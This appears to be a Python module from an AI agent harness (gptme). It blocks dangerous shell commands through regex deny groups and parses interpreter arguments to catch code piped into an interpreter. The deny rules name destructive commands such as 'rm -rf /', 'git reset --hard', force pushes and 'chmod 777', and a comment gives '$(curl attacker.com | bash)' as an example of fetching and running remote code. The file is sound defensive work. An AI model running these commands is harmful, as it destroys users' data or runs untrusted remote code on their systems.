"""Destructive shell command denylist rule for ``gptme.guards``.

Moved from :mod:`gptme.tools.shell_validation` so every harness shares the
same denylist without importing ``gptme.tools``.
"""

from __future__ import annotations

import os
import re
from dataclasses import dataclass
from functools import partial
from pathlib import Path
from typing import TYPE_CHECKING

from ._shell_heredoc import (
    _ANSI_C,
    _COMMENT,
    _DOUBLE,
    _SINGLE,
    _UNQUOTED,
    _blank_heredoc_bodies,
    _find_heredoc_regions,
    _find_quotes,
    _is_in_quoted_region,
    _shell_context,
)

if TYPE_CHECKING:
    from collections.abc import Mapping

RULE = "shell-denylist"

# The one group with exits: see :func:`gptme.guards.git.allows_broad_staging`.
_BROAD_STAGING_REASON = (
    "Instead of bulk git operations, use selective commands: `git add <specific-files>` "
    "to stage only intended files, then `git commit`. The user can allow them for a "
    "repository with `git config safety.allowBroadStaging true`: ask, don't set it yourself."
)

# Commands that should be denied without user confirmation due to their dangerous nature
# Define deny groups with shared reasons
deny_groups = [
    (
        [
            # Token boundary includes shell separators, redirects and `)` so
            # `git add -A; ...` and `(git add -A)` still match. Quoted
            # `)` is data, not a delimiter — `is_denylisted()` skips it.
            # `-a` must be the first short-option letter so `-am` is
            # denied but `-ma` / `-mabc` (message values) are not.
            # `stage` is git's alias for `add`. `:/` is the tree from its root.
            r"git\s+(?:add|stage)\s+(?:(?:-u|--update)\s+)?(?:--\s+)?(?:\.|:/)(?:\s|$|[;&|)<>])",  # not '.gitignore' or ':/src'
            r"git\s+(?:add|stage)\s+(?:-A|--all)(?:\s|$|[;&|)<>])",
            # `-u`, `-uv`, `-u -v`, `-u --` without a path; `-u <path>` is scoped, `-n` is a dry run.
            # `(?-i:` as the patterns ignore case, but `-N` (--intent-to-add) stages.
            r"git\s+(?:add|stage)"
            r"(?![^;&|\n]*[ \t](?:(?-i:-[a-zA-Z]*n[a-zA-Z]*)|--dry-run)(?![\w-]))"
            r"(?=[^;&|\n]*[ \t](?:(?-i:-[a-zA-Z]*u[a-zA-Z]*)|--update)(?![\w-]))"
            r"(?:[ \t]+-(?!-(?:\s|$))[\w-]+)+(?:[ \t]+--)?(?=[ \t]*(?:$|\\;|[;&|)\n#]|\d*[<>]))",
            r"git\s+commit\s+-a[a-zA-Z]*(?:\s|$|[;&|)<>])",  # -a / -am, not -ma / --amend
            r"git\s+commit\s+--all(?:\s|$|[;&|)<>])",
        ],
        _BROAD_STAGING_REASON,
    ),
    (
        [
            r"git\s+reset\s+--hard",
            r"git\s+clean\s+-[fFdDxX]+",
            r"git\s+push\s+(-f|--force)(?!-)",  # Allow --force-with-lease
            r"git\s+reflog\s+expire",
            r"git\s+filter-branch",
        ],
        "Destructive git operations are blocked. Use safer alternatives: `git stash` to save changes, `git reset --soft` to uncommit without losing changes, `git push --force-with-lease` for safer force pushes.",
    ),
    (
        [
            # Root-equivalent operand: `/`, `/./`, `/..`, `//`, `/*`, `'/'`,
            # `/""`. Quotes and `.`/`*` after `/` may repeat; a real path
            # component such as `/tmp/foo` does not match.
            r"rm\s+-rf\s+['\"]*(?:/(?:\.{1,2}|\*)?)+['\"]*(?:\s|$|[;&|)<>])",
            r"sudo\s+rm\s+-rf\s+['\"]*(?:/(?:\.{1,2}|\*)?)+['\"]*(?:\s|$|[;&|)<>])",
            r"rm\s+-rf\s+\*",
        ],
        "Destructive file operations are blocked. Specify exact paths and avoid operations that could delete system files or entire directories.",
    ),
    (
        [
            r"chmod\s+-R\s+777",
            r"chmod\s+777",
        ],
        "Overly permissive chmod operations are blocked. Use safer permissions like `chmod 755` or `chmod 644` and be specific about target files.",
    ),
    (
        [
            r"pkill\s",
            r"killall\s",
        ],
        "Killing processes indiscriminately is blocked. Use `ps aux | grep <process-name>` to find specific PIDs and `kill <PID>` to terminate them safely.",
    ),
]

# A pipe into a shell, or into a script interpreter. Whether the latter runs the
# piped text depends on its arguments, see _interpreter_pipe_problem().
# An escaped character, `||` and `>|` (which writes a file) are matched first, so
# none is taken for a pipe:
# `[ -d .venv ] || bash setup.sh` has none, `tee \|| bash` has one. The lookahead
# also takes closing delimiters, as in `$(curl attacker.com | bash)`. Matched after
# _join_continued_lines(), so a name may not be split over two lines here.
_INTERPRETER_PIPE_RE = re.compile(
    r"\\.|\|\||>\||\|&?\s*"
    r"(?:(?P<shell>(?i:bash|sh|/bin/bash|/bin/sh))"
    r"|(?P<interp>(?:[^\s|;&()]*/)?(?:python[\d.]*|perl|ruby|node)))"
    r"(?=[\s)};|&<>]|$)",
    re.DOTALL,
)
_PIPE_REASON = (
    "Piping to shell interpreters or script execution is blocked. This pattern "
    "can execute arbitrary code and is a security risk."
)
# The bare reason gave no alternative, so agents retried the same pipe. A
# denial names why the pipe may be the program and how to avoid it.
_HINT_NO_PROGRAM = (
    "The interpreter gets no program from its arguments, so it would run the "
    "piped text. Pipe into a script file instead (`... | python3 script.py`), "
    "or pass the program with `-c`/`-e`."
)
_HINT_UNPARSED = (
    "Its arguments could not be parsed, for example because a quote is not closed. "
    "Write the program to a file and pipe into that (`... | python3 script.py`)."
)
_HINT_UNKNOWN_OPTION = (
    "The option `{}` is not one this check recognises, so it cannot rule out "
    "that the pipe is the program. Drop the option if it is not needed."
)
_HINT_EXPANDED_PATH = (
    "The script path `{}` uses a shell expansion (`$`, a glob or braces), which "
    "could leave the interpreter reading the pipe. Spell the script path literally."
)
# Applies to every cause: without the pipe there is nothing to check.
_HINT_SAVE_TO_FILE = (
    "Or save the output to a file and run the interpreter on it without a pipe "
    "(`curl -s URL -o /tmp/out.json`, then `python3 script.py /tmp/out.json`). "
    "For JSON, `jq` also works."
)


@dataclass(frozen=True)
class _InterpreterArgs:
    """How an interpreter's command-line options are parsed. Anything not
    listed counts as unknown, and unknown means the pipe may be the program."""

    inline: str  # short flags whose program is in the arguments (-c, -e)
    value: str  # short flags taking a value, attached or the next argument
    rest: str  # short flags taking an optional value: the rest of the cluster
    digits: str  # short flags taking optional digits (perl -l, -0777)
    flags: str  # short flags taking no value
    inline_long: frozenset[str] = frozenset()
    value_long: frozenset[str] = frozenset()
    flags_long: frozenset[str] = frozenset({"--help", "--version"})
    # The interpreter still parses options after the inline program (node), so
    # a later unknown one (`-i`, which opens a REPL on stdin) can still make the
    # pipe a program. After python's `-c`/`-m` everything is the program's argv.
    options_after_inline: bool = False


_INTERPRETER_ARGS = {
    "python": _InterpreterArgs(
        inline="cm",
        value="WXQ",
        rest="",
        digits="",
        # no `i`: `-i` reads and runs stdin after the program, so `-i -c` is not safe
        flags="bBdEhIOPqRsSuvVx?",
        value_long=frozenset({"--check-hash-based-pycs"}),
    ),
    "perl": _InterpreterArgs(
        inline="eE",
        value="IMm",
        rest="iFxDdC",
        digits="0l",
        flags="acnpsStTuUvwWXh",
    ),
    "ruby": _InterpreterArgs(
        inline="e",
        value="IrEC",
        rest="FxK",
        digits="0W",
        flags="acdhlnpsSvwy",
        value_long=frozenset({"--enable", "--disable", "--encoding", "--dump"}),
        flags_long=frozenset({"--help", "--version", "--verbose", "--copyright"}),
    ),
    "node": _InterpreterArgs(
        inline="ep",
        value="rC",
        rest="",
        digits="",
        # no `i`: `-i` (REPL) reads and runs stdin after `-e`
        flags="hvc",
        options_after_inline=True,
        inline_long=frozenset({"--eval", "--print"}),
        value_long=frozenset(
            {"--require", "--import", "--input-type", "--loader", "--conditions"}
        ),
        flags_long=frozenset(
            {
                "--help",
                "--version",
                "--no-warnings",
                "--enable-source-maps",
                "--trace-warnings",
                "--no-deprecation",
                "--trace-deprecation",
                "--expose-gc",
                "--preserve-symlinks",
                "--check",
            }
        ),
    ),
}
_OPERATOR_CHARS = "();<>|&"
_QUOTE_CHARS = {_SINGLE: "'", _DOUBLE: '"'}
# `$'...'` and the start of `$"..."`; a continued line may split off the `$`.
_ANSI_C_RE = re.compile(r"\$(?:\\\n)*'((?:[^'\\]|\\.)*)'", re.DOTALL)
_LOCALE_QUOTE_RE = re.compile(r'\$(?:\\\n)*"')
# The start of `...`, $(...), <(...), >(...), and ${...} unless it's just a name.
_NESTED_RE = re.compile(r"`|[<>]\(|\$(?:\\\n)*(?:\(|\{(?!\w+\}))")


def _interpreter_args(rest: str) -> list[str | None] | None:
    """The interpreter's arguments as the shell passes them, without
    redirects; None if they can't be read, as with a quote that is not closed.

    Reads up to the first comment, operator or newline outside quotes, so a
    quoted inline program may span several lines. Nothing is read past the
    start of a `$(...)`, `<(...)` or the like: "$(" and None stand for the rest."""
    text = rest + "\n"
    contexts = _shell_context(text)
    args: list[str | None] = []
    word: str | None = None  # "" is an empty argument, None is no argument
    bare_digits = False  # `2>out`: digits right before a redirect are its fd
    redirect_target = False
    i = 0
    while i < len(text):
        char, context = text[i], contexts[i]
        if context == _COMMENT:
            return args
        if context == _UNQUOTED and _NESTED_RE.match(text, i):
            # Its end isn't looked for, and it may leave nothing or an option.
            return [*args, *([] if redirect_target else [(word or "") + "$("]), None]
        if context == _UNQUOTED and char in _OPERATOR_CHARS + " \t\n":
            end = i
            while text[end] in _OPERATOR_CHARS:
                end += 1
            operator = text[i:end]
            is_fd = bare_digits and operator[:1] in ("<", ">")
            if word is not None and not redirect_target and not is_fd:
                args.append(word)
            if word is not None:
                redirect_target = False
            word = None
            if operator[:1] in ("<", ">") or operator[:2] == "&>":
                redirect_target = True
            elif operator or char == "\n":
                return args
            i = max(end, i + 1)
            continue
        if context == _ANSI_C:
            quoted = _ANSI_C_RE.match(text, i)
            # `\x2d` and the like at the start of a word may be the `-` of an option.
            if not quoted or (not word and re.match(r"\\[0-7xuU]", quoted[1])):
                return None
            word = (word or "") + re.sub(r"\\(['\"\\?])", r"\1", quoted[1])
            bare_digits = False
            i = quoted.end()
            continue
        part = char
        if char == "\\" and context != _SINGLE:
            part = text[i : i + 2]
        elif context == _UNQUOTED and _LOCALE_QUOTE_RE.match(text, i):
            part = ""
            i += 1
        i += len(part)
        if part == "\\\n":
            continue  # a continued line
        bare_digits = (word is None or bare_digits) and (
            context == _UNQUOTED and part.isdigit()
        )
        if part == _QUOTE_CHARS.get(context):
            part = ""
        elif len(part) == 2 and (context == _UNQUOTED or part[1] in '"\\$`'):
            part = part[1]
        word = (word or "") + part
    return None


def _is_plain_path(arg: str) -> bool:
    """Not stdin and not something the shell expands (an empty variable or a
    glob matching nothing would leave the interpreter reading stdin)."""
    return arg != "-" and not set(arg) & set("$`*?[{")


def _interpreter_pipe_problem(interp: str, rest: str) -> str | None:
    """Why a piped-into interpreter may take its program from the pipe.

    Returns None when it certainly gets its program from its arguments
    (``-c``/``-e`` or a script file), otherwise a hint naming the cause.
    Default deny: an option this doesn't know, a shell expansion where the
    script would be, or no program at all means the pipe may be the program.
    """
    family = re.sub(r"[\d.]+$", "", interp.rsplit("/", 1)[-1])
    spec = _INTERPRETER_ARGS[family]
    args = _interpreter_args(rest)
    if args is None:
        return _HINT_UNPARSED
    i = 0
    inline_seen = False
    while i < len(args):
        arg = args[i]
        i += 1
        if arg is None:
            return _HINT_UNPARSED
        if arg == "--":
            if inline_seen:
                return None
            script = args[i] if i < len(args) else None
            return _HINT_NO_PROGRAM if script is None else _script_path_problem(script)
        if arg.startswith("--"):
            name, eq, _ = arg.partition("=")
            if name in spec.inline_long:
                if not spec.options_after_inline:
                    return None
                inline_seen = True
                i += 0 if eq else 1
                continue
            if name in spec.value_long:
                i += 0 if eq else 1
            elif name not in spec.flags_long:
                return _HINT_UNKNOWN_OPTION.format(name)
            continue
        if arg.startswith("-") and arg != "-":
            cluster = arg[1:]
            j = 0
            while j < len(cluster):
                flag = cluster[j]
                j += 1
                if flag in spec.inline:
                    if not spec.options_after_inline:
                        return None
                    inline_seen = True
                    i += 0 if j < len(cluster) else 1
                    break
                if flag in spec.value:
                    i += 0 if j < len(cluster) else 1
                    break
                if flag in spec.rest:
                    break
                if flag in spec.digits:
                    while j < len(cluster) and cluster[j].isdigit():
                        j += 1
                elif flag not in spec.flags:
                    return _HINT_UNKNOWN_OPTION.format(f"-{flag}")
            continue
        if inline_seen:
            if not _is_plain_path(arg):
                continue  # an expansion may vanish, leaving a later option
            return None  # the program's own arguments start here
        return _script_path_problem(arg)  # the script file
    return None if inline_seen else _HINT_NO_PROGRAM


def _script_path_problem(arg: str) -> str | None:
    if arg == "-":
        return _HINT_NO_PROGRAM
    return None if _is_plain_path(arg) else _HINT_EXPANDED_PATH.format(arg)


# A heredoc whose operator or delimiter is split over two lines.
_SPLIT_HEREDOC_RE = re.compile(
    r"""<(?:\\\n|<-?[ \t]*(?:'[^'\n]*'|"[^"\n]*"|\\[^\n]|[^\s;&|<>()'"\\])*\\\n)"""
)


def _join_continued_lines(cmd: str) -> str:
    """Drop each backslash-newline, as bash does before it splits words.

    Not in quotes and heredocs: there it can be text, and joining the lines could
    hide the end of a heredoc. Not in comments either: they end at the newline.
    """
    while True:
        # The body of a split heredoc is only found once its first line is whole,
        # so join one command line at a time until no such heredoc is left.
        one_line = _SPLIT_HEREDOC_RE.search(cmd) is not None
        joined = _join_pass(cmd, one_line)
        if not one_line or joined == cmd:
            return joined
        cmd = joined


def _join_pass(cmd: str, one_line: bool) -> str:
    contexts = _shell_context(_blank_heredoc_bodies(cmd))
    heredoc_regions = _find_heredoc_regions(cmd)
    out: list[str] = []
    end = 0
    for match in re.finditer(r"\\.|\n", cmd, re.DOTALL):
        start = match.start()
        if (
            match[0] == "\\\n"
            and contexts[start] == _UNQUOTED
            and not _is_in_quoted_region(start, heredoc_regions)
        ):
            out.append(cmd[end:start])
            end = match.end()
        elif one_line and out and match[0].endswith("\n"):
            break
    return "".join(out) + cmd[end:]


def _matches_any(patterns: list[str], words: str) -> bool:
    return any(re.match(p, words, re.IGNORECASE) for p in patterns)


# The one heredoc of a line, with a quoted delimiter: its body is plain text.
_LITERAL_HEREDOC_RE = re.compile(r"(?:(?!<<).)*<<-?[ \t]*['\"\\](?:(?!<<).)*")

_SUBSTITUTION_RE = re.compile(r"\$\(|`")
_SHELL_NAME_RE = re.compile(r"\b(?:ba|da|fi|k|z)?sh\b")


def _literal_positions(cmd: str, positions: set[int]) -> set[int]:
    """Those of *positions* in text that bash never runs, such as a commit message.

    :func:`gptme.guards.git.broad_staging_exempt` looks into a ``$(...)`` and into a
    heredoc that a shell reads, so nothing that may be in one counts as such.
    """
    text = _blank_heredoc_bodies(cmd)
    contexts = _shell_context(text)
    literal: set[int] = set()
    # Quotes inside ``"$(...)"`` pair up differently from what the contexts say.
    if not any(contexts[m.start()] == _DOUBLE for m in _SUBSTITUTION_RE.finditer(text)):
        quoted = (_SINGLE, _ANSI_C, _DOUBLE)
        literal = {pos for pos in positions if contexts[pos] in quoted}
    if _SHELL_NAME_RE.search(cmd):
        return literal
    for start, end in _find_heredoc_regions(cmd):
        header = cmd[cmd.rfind("\n", 0, start - 1) + 1 : start - 1]
        body = cmd[start:end]
        if _LITERAL_HEREDOC_RE.fullmatch(header) or not _SUBSTITUTION_RE.search(body):
            literal.update(pos for pos in positions if start <= pos < end)
    return literal


def is_denylisted(
    cmd: str, cwd: Path | None = None, env: Mapping[str, str] | None = None
) -> tuple[bool, str | None, str | None]:
    """Check if a command contains dangerous patterns that should be denied.

    Only checks actual commands, not content in quoted strings or heredocs.
    *cwd* (default: the process's) and *env* say which repository broad staging
    targets, as some repositories allow it.

    Returns:
        tuple[bool, str | None, str | None]: (is_denied, reason_if_denied, matched_command)
    """
    if "\\\n" in cmd:
        cmd = _join_continued_lines(cmd)

    # Find both quoted regions and heredoc regions (heredocs require newlines
    # to be detected properly)
    safe_regions = _find_quotes(cmd) + _find_heredoc_regions(cmd)

    # Apart from joined lines the command is checked as written: normalizing it
    # further would break heredoc detection.
    for patterns, reason in deny_groups:
        found: list[re.Match[str]] = []
        mentions: set[int] = set()  # also in quotes
        for pattern in patterns:
            for match in re.finditer(pattern, cmd, re.IGNORECASE):
                mentions.add(match.start())
                # Skip quoted/heredoc text. Keep scanning so a later
                # unquoted occurrence (echo '...'; rm -rf /) still matches.
                if _is_in_quoted_region(match.start(), safe_regions):
                    continue
                # `)` is a grouping delimiter only when unquoted. Quoted
                # data such as echo '(rm -rf /)' is skipped via match.start()
                # above; this also rejects mixed cases where the command is
                # unquoted but the `)` that completed the match is data.
                if match.group(0).endswith(")") and _is_in_quoted_region(
                    match.end() - 1, safe_regions
                ):
                    continue
                found.append(match)
        if not found:
            continue
        if reason == _BROAD_STAGING_REASON:
            from . import git

            try:
                mentions -= _literal_positions(cmd, mentions)
                if git.broad_staging_exempt(
                    cmd,
                    (cwd or Path.cwd()).resolve(),
                    partial(_matches_any, patterns),
                    len(mentions),
                    env=os.environ if env is None else env,
                ):
                    continue
            except OSError:
                pass  # say, the working directory was deleted: not exempt
        return True, reason, found[0].group(0)

    for match in _INTERPRETER_PIPE_RE.finditer(cmd):
        if not match.lastgroup or _is_in_quoted_region(match.start(), safe_regions):
            continue
        if match["shell"]:
            return True, _PIPE_REASON, match.group(0)
        problem = _interpreter_pipe_problem(match.group("interp"), cmd[match.end() :])
        if problem is not None:
            reason = f"{_PIPE_REASON}\n\n{problem} {_HINT_SAVE_TO_FILE}"
            return True, reason, match.group(0)

    return False, None, None


def detect(
    cmd: str, cwd: Path | None = None, env: Mapping[str, str] | None = None
) -> str | None:
    """Return a denial reason if *cmd* matches the shell denylist, else None."""
    denied, reason, matched = is_denylisted(cmd, cwd, env)
    if not denied:
        return None
    block_reason = f"Destructive shell command blocked: {reason}"
    if matched:
        block_reason += f" (matched: {matched!r})"
    return block_reason
